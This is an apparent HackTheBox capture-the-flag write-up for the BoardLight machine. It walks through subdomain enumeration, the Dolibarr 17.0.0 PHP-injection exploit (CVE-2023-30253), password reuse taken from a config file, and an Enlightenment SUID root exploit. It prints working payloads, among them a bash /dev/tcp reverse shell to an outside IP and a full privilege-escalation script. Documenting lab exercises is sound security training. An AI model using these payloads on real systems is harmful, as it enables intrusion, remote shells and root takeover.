---
title: "BoardLight HackTheBox Writeup: Dolibarr RCE and SUID Abuse"
description: >-
  BoardLight HackTheBox Easy Linux machine writeup covering Subdomain
  Enumeration, Dolibarr 17.0.0 Exploitation - CVE-2023-30253, Information
  Leakage (User Pivoting), Enlightenment SUID Binary Exploitat
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - boardlight
  - subdomain-enumeration
  - dolibarr-17-0-0-exploitation-cve-2023-30253
  - information-leakage-user-pivoting
  - penetration-testing
  - privilege-escalation
---

# BoardLight

{% embed url="https://app.hackthebox.com/machines/BoardLight" %}

{% hint style="warning" %}
**Skills:**

* Subdomain Enumeration
* Dolibarr 17.0.0 Exploitation - CVE-2023-30253
* Information Leakage (User Pivoting)
* Enlightenment SUID Binary Exploitation (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (775).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (776).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.11 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{CA076EB7-6467-41EB-9F5E-A6BBD3415CC8}.png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard (22.80)

<figure><img src="../../../.gitbook/assets/image (777).png" alt="" width="563"><figcaption></figcaption></figure>

Port version scan with Nmap:

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,80 10.10.11.11 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (778).png" alt=""><figcaption></figcaption></figure>

## Port 80 - HTTP

**Analysis with WhatWeb:** We identify an email containing a domain name: `board.htb`.

<figure><img src="../../../.gitbook/assets/image (779).png" alt=""><figcaption></figcaption></figure>

To resolve domain names into IP addresses via DNS, we insert the domain name associated with its IP address into the `/etc/hosts` file:

<figure><img src="../../../.gitbook/assets/image (780).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (781).png" alt=""><figcaption></figcaption></figure>

## Web Enumeration

**Search for directories with Feroxbuster:**

```bash
feroxbuster -u http://board.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

No relevant results found.

<figure><img src="../../../.gitbook/assets/image (782).png" alt=""><figcaption></figcaption></figure>

**Enumeration of subdomains with Gobuster:**

```bash
gobuster vhost -u http://board.htb/ --append-domain -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 200
```

We discover a subdomain: `crm.board.htb`..

<figure><img src="../../../.gitbook/assets/{D61F13B4-4E09-42B7-97FA-0D6C5D99248B}.png" alt=""><figcaption></figcaption></figure>

We add it to `/etc/hosts`

<figure><img src="../../../.gitbook/assets/image (783).png" alt="" width="563"><figcaption></figcaption></figure>

## Vulnerability CMS Dolibarr

<figure><img src="../../../.gitbook/assets/{82BF6075-0650-49E9-804E-8A4335B3352E}.png" alt=""><figcaption></figcaption></figure>

**Connection without authentication:** A connection attempt with random credentials logs in as administrator but without permissions.

<figure><img src="../../../.gitbook/assets/{BB128B85-5003-4442-8204-49C16AF1B2FE}.png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{F8F7304E-7BAE-49E2-BEEB-D9DD176B70FA}.png" alt=""><figcaption></figcaption></figure>

### **Manual Exploitation**

**Creation of a malicious site:**

In the site creation section, we insert malicious PHP code:

<figure><img src="../../../.gitbook/assets/{57D72273-2C7D-4109-8D87-B8FC96C2E949}.png" alt=""><figcaption></figcaption></figure>

```php
<section id="pwned" contenteditable="true"><?PhP system("whoami"); ?></section>
```

<figure><img src="../../../.gitbook/assets/image (789).png" alt=""><figcaption></figcaption></figure>

We confirm the execution of orders.

<figure><img src="../../../.gitbook/assets/image (790).png" alt=""><figcaption></figcaption></figure>

**Reverse Shell :**

Listening:

```bash
nc -nvlp 443
```

PHP code for a reverse shell:

```php
<?phP
system($_GET['bash -c "bash -i >%26 /dev/tcp/10.10.14.47/443 0>%261"']);
?>
```

<figure><img src="../../../.gitbook/assets/{98AECE2A-9CC2-4EE0-891D-B7E8055E9580}.png" alt=""><figcaption></figcaption></figure>

### **Automated Exploitation**

{% embed url="https://github.com/Rubikcuv5/cve-2023-30253" %}

**Installation of dependencies:**

```bash
pip3 install -r requirements.txt 
```

**Executing the script:**

Test order (whoami)

```bash
python3 exploit.py --url http://crm.board.htb -u admin -p admin -c whoami
```

<figure><img src="../../../.gitbook/assets/image (785).png" alt=""><figcaption></figcaption></figure>

#### Reverse shell

```bash
python3 exploit.py --url http://crm.board.htb -u admin -p admin -r 10.10.14.47 443
```

<figure><img src="../../../.gitbook/assets/image (786).png" alt=""><figcaption></figcaption></figure>

#### Terminal Stabilization

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

## User Pivoting - Larissa

The objective is to pivot towards the user **larissa**.

<figure><img src="../../../.gitbook/assets/{733E7776-95B5-442F-9392-E741F2B86852}.png" alt=""><figcaption></figcaption></figure>

### Enumeration of information

In the `web` directory located in `htbdocs`, we find a folder named `conf` containing a **conf.php** file. This file contains the following information:

<figure><img src="../../../.gitbook/assets/image (791).png" alt=""><figcaption></figcaption></figure>

* password: `serverfun2$2023`!!

#### SSH connection

With the information retrieved, let's try to connect to the machine via SSH:

```bash
ssh larissa@10.10.11.11
```

**Result:** The connection works.

<figure><img src="../../../.gitbook/assets/{14CBF43C-5C33-4E8F-BF0D-3ED2C65DE848}.png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/image (792).png" alt=""><figcaption></figcaption></figure>

## Privilege Escalation

### SUID - Enlightenment

We start by searching for SUID files owned by our user. To do this, run the following command:

```bash
find / -perm -4000 2>/dev/null
```

Analyzing the output, we notice the presence of the **enlightenment** binary.

<figure><img src="../../../.gitbook/assets/image (769).png" alt=""><figcaption></figcaption></figure>

We are exploring vulnerabilities associated with this binary. After some research, we identify an exploit applicable for version **0.25.4**.

{% embed url="https://www.exploit-db.com/exploits/51180" %}

<figure><img src="../../../.gitbook/assets/image (770).png" alt=""><figcaption></figcaption></figure>

However, checking the current version of Enlightenment installed on the system, we find that it is version **0.23.1**, an older version.

<figure><img src="../../../.gitbook/assets/image (771).png" alt=""><figcaption></figcaption></figure>

We are testing the following exploit to exploit the vulnerability:

```bash
#!/usr/bin/bash

file="/usr/lib/x86_64-linux-gnu/enlightenment/utils/enlightenment_sys"
mkdir -p /tmp/net
mkdir -p "/dev/../tmp/;/tmp/exploit"
echo "/bin/sh" > /tmp/exploit
chmod a+x /tmp/exploit
${file} /bin/mount -o noexec,nosuid,utf8,nodev,iocharset=utf8,utf8=0,utf8=1,uid=$(id -u), "/dev/../tmp/;/tmp/exploit" /tmp///net
rm -rf /tmp/exploit
rm -rf /tmp/net
```

```bash
./exploit.sh
```

After running the exploit, we get a shell with root privileges.

<figure><img src="../../../.gitbook/assets/image (772).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (774).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (773).png" alt="" width="425"><figcaption></figcaption></figure>
